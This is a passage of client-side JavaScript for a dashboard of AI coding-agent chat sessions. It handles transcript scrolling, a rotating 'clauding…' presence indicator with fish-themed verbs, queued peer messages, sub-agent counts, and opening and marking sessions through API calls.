  if (pill !== log.lastElementChild) log.append(pill);
  pill.classList.add('on');
  noteMotion(state.current, 'pill', replies);
}

const logSize = log => `${log.clientWidth} ${log.clientHeight}`;

$('#log').addEventListener(
  'scroll',
  () => {
    const log = $('#log');

    const size = logSize(log);

    // Firefox moves it itself as its lines wrap anew, and says so before the resize: nobody scrolled
    if (size === logView.size) logView.atEnd = log.scrollHeight - log.scrollTop - log.clientHeight < 80;
    logView.size = size;
    if (logView.atEnd) logNew(0);
    if (!SCROLL_TIMELINES) $('#shead').style.setProperty('--shade', Math.min(1, log.scrollTop / 24).toFixed(2)); // the header's shadow, by hand
  },
  { passive: true },
);

// Its lines wrap anew as a tab opens beside it or the window narrows, and no scroll is said of that: read at its end, its
// end stays in sight (2026-12-26). A chat's: Home, drawn in the same box, is read from its top
new ResizeObserver(() => {
  const log = $('#log');

  logView.size = logSize(log);

  if (state.current && logView.atEnd && log.clientWidth && !findsLog(state.sessions.get(state.current))) {
    log.scrollTop = log.scrollHeight;
  }
}).observe($('#log'));

// Presence at the foot of the transcript (2026-09-27, night): while the open chat is clauding, Claude's mark and the
// word — a reply on its way is seen where you are reading, not only on the card — with the sub-agents' count when
// there is one; while it is asking, the question in the card's red. Kept the last thing in the log, gone when the
// chat is neither; called from renderLog and from the session event, which is where the state flips. phaseAnims puts
// the mark in step with the divider's.
// Fish verbs (2026-10-11, Claude Code's spinner verbs): while the presence line says the chat is clauding, its word
// changes every VERB_MS to one of a fish market's — rolled up and in, shimmering like the first — in place, so the
// line's markup, and every check that reads it as it comes, still start at *clauding…*.
const VERBS = [
  'trawling…',
  'filleting…',
  'netting…',
  'haggling…',
  'gutting…',
  'brining…',
  'scaling…',
  'deboning…',
  'reeling in…',
  'casting…',
  'salting…',
  'shoaling…',
  'smoking…',
  'clauding…',
];

const VERB_MS = 3200;
let verbAt = 0;

setInterval(() => {
  const box = !document.hidden && document.querySelector('#log > .presence .verb');

  if (!box) return;

  const old = box.lastElementChild;
  const nu = html2el(`<span class="vw">${shim(VERBS[verbAt++ % VERBS.length])}</span>`);

  box.append(nu);
  phaseAnims();

  if (REDUCED.matches || !old) {
    old?.remove();
    return;
  }

  old.animate(
    [
      { transform: 'none', opacity: 1 },
      { transform: 'translateY(-90%)', opacity: 0 },
    ],
    { duration: 220, easing: EASE_OUT, fill: 'forwards', id: 'verb' },
  ).onfinish = () => old.remove();

  nu.animate(
    [
      { transform: 'translateY(90%)', opacity: 0 },
      { transform: 'none', opacity: 1 },
    ],
    { duration: 340, easing: SPRING, id: 'verb' },
  );
}, VERB_MS);

/** Another chat's messages waiting for this one's turn to end (2026-10-31): before the presence line, gone once taken. */
function renderPeerQueue(log, session) {
  const html = (session?.peerQueue || [])
    .map(
      message =>
        `<div class="msg peer queued"><span class="vh">A message from another chat, waiting for this one's turn to end: </span>${peerFrom(message, '<b class="pq">queued</b>')}<div class="bubble"><div class="text">${esc(message.text)}</div></div></div>`,
    )
    .join('');

  let el = log.querySelector(':scope > .peerq');

  if (!html) {
    el?.remove();
    return;
  }

  if (!el) el = html2el('<div class="peerq"></div>');

  if (el.dataset.html !== html) {
    el.innerHTML = html;
    el.dataset.html = html;
  }

  const after = log.querySelector(':scope > .presence, :scope > .lognew');

  if (el.parentNode !== log || el.nextElementSibling !== after) log.insertBefore(el, after);
}

/** Its agents beside *clauding…*: how many, and how many gone quiet, a press from their tab. */
function agAtWork(session) {
  const out = (session.agentRows || []).filter(agOut);
  const all = Math.max(out.length, session.agents || 0);
  const quiet = out.filter(agQuiet).length;

  return all
    ? ` <em>· <button type="button" class="aglnk" title="Its sub-agents, on a tab · ⇧⌘A">${all} agent${all === 1 ? '' : 's'} at work${quiet ? `, <b class="agq">${quiet} quiet</b>` : ''}</button></em>`
    : '';
}

function renderPresence() {
  const log = $('#log');
  const session = state.sessions.get(state.current);

  renderPeerQueue(log, session);
  lastFoot(log, session);
  log.classList.toggle('working', session?.status === 'working'); // a tool call without its result turns only while the chat works

  const html = !session
    ? ''
    : session.status === 'working'
      ? `<div class="presence" title="Claude is working on a reply">${PIX}<span class="w"><span class="verb"><span class="vw">${shim('clauding…')}</span></span>${agAtWork(session)}</span></div>`
      : asking(session)
        ? `<div class="presence ask">${askHtml(session)}</div>`
        : '';

  let el = log.querySelector(':scope > .presence');

  if (!html) {
    el?.remove();
    return;
  }

  const stick = log.scrollHeight - log.scrollTop - log.clientHeight < 80;
  const pill = log.querySelector(':scope > .lognew');

  const place = node => (pill ? log.insertBefore(node, pill) : log.append(node)); // last, but for the new-reply pill

  if (!el || el.dataset.html !== html) {
    const node = html2el(html);

    node.dataset.html = html;
    if (el) el.replaceWith(node);
    else place(node);
    el = node;
    phaseAnims();
  }

  if (el.nextElementSibling && el.nextElementSibling !== pill) place(el);

  if (stick) log.scrollTop = log.scrollHeight;
}

// Located (2026-10-11): a chat opened from somewhere other than its card — ⌥⌘K, the launcher, a notification, the
// tile, the home — flashes its card once, a light sweeping across it, so the eye finds where it lives.
function locateCard(id) {
  const card = document.querySelector(`#slist > .card[data-id="${CSS.escape(id)}"]`);

  if (!card || REDUCED.matches || prefs.listHidden) return;
  card.querySelector(':scope > .loc')?.remove();
  const sweep = html2el('<span class="loc" aria-hidden="true"><i></i></span>');

  card.append(sweep);
  noteMotion(id, 'locate');

  sweep.firstElementChild.animate([{ transform: 'translateX(-100%)' }, { transform: 'translateX(250%)' }], {
    duration: 650,
    easing: 'cubic-bezier(.4, 0, .2, 1)',
    id: 'locate',
  }).onfinish = () => sweep.remove();
}

// The board showed the chat (2026-10-12): the server keeps when, and a reply after it is a new one (the New replies
// filter, the Dock's badge). On opening it, and on a reply landing while it is the chat in front; the
// summary is told at once, so its card does not wait for the server's push to stop being new.
function markSeen(id) {
  const session = state.sessions.get(id);
  const at = new Date().toISOString();

  if (!session) return;
  if (session.seenAt) session.seenAt = at;
  api('POST', `/api/sessions/${encodeURIComponent(id)}/seen`).catch(() => {});
}

async function openSession(id, { locate = false } = {}) {
  const was = state.current;

  if (id !== was) usedChat();
  keepLeftAt(state.sessions.get(id));
  if (id !== was) drawer.err = null; // a failure to start a drawer is the chat's it happened on (2026-10-07)
  state.current = id;
  if (id !== was) emit('chat:current', id);
  else chatInSight(); // the open chat's card, pressed beside a place that has its column: the chat's again
  state.unread.delete(id);
  hidePr();
  markSeen(id);
  // the address names the open chat at once (2026-10-02; after the fetch before, so a chat left before its answer
  // came put its id back over the next one's, and a link to that one was then no change of hash)
  if (location.hash !== `#${id}${tvHash(id)}`) history.replaceState(null, '', `#${id}${tvHash(id)}`); // and the timeline's narrow beside it (2026-10-17)
  const s0 = state.sessions.get(id);

  // a deep link, a notification or the bar's count can point at a chat outside the project in view: the filter lets go,
  // and ⌥⌘P ⌥⌘P brings it back. It never takes a value you did not give it (2026-11-04, round XXV; it moved to the chat's folder, in silence).
  if (s0 && listFilter()?.scope !== 'all' && !inProject(s0, projectStub(prefs.project))) scopeTo(ALL); // a filter over every project's chats shows it as it is (2026-12-12)
  renderBoard();

  if (locate && s0) {
    document.querySelector(`#slist > .card[data-id="${CSS.escape(id)}"]`)?.scrollIntoView({ block: 'nearest' });
    locateCard(id);
  }

  if (id !== was || logAsk.why) logWaits();
  if (s0) renderHead(s0);
  if (s0) syncTerm(s0); // the tab it was on comes back at once — a page in the pane, its zsh; the drawer after the fetch (a chat not yet in the snapshot keeps what is attached until then)
  const ask = awaitEntries(id);
  const seen = sessionSeen.get(id) || 0;
  let why = '';

  const data = await api('GET', `/api/sessions/${id}/messages`).catch(error => {
    why = logWhy(error);
    return null;
  });

  if (!newest(ask)) return; // asked again since — this chat or another: that answer is the one

  if (!data) {
    if (state.current === id) {
      logAsked(false, why);
      takeEntries(id, { entries: [] });
      renderLog();
    }

    return;
  } // nothing to show but what the stream brings

  // another chat opened while this one's answer was on its way (⌥⌘↓ ⌥⌘↑ in quick succession): the answer is stale
  // (2026-10-02) — it drew this chat's transcript under the other's header
  if (state.current !== id) return;
  const s1 = takeSession(id, data, seen);

  logAsked(false);
  takeEntries(id, data);
  renderHead(s1);
  renderLog();
  syncTerm(s1);

  // A chat the snapshot did not have yet — the drawer's new one, told of over the `terminal` event before its own
  // `session` push — gets its card, and the project switch above, from the answer.
  if (!s0) {
    if (listFilter()?.scope !== 'all' && !inProject(data.session, projectStub(prefs.project))) scopeTo(ALL);
    renderBoard();
  }

  $('#log').scrollTop = $('#log').scrollHeight;
  document.querySelector(`#slist > .card[data-id="${id}"]`)?.scrollIntoView({ block: 'nearest' });
}
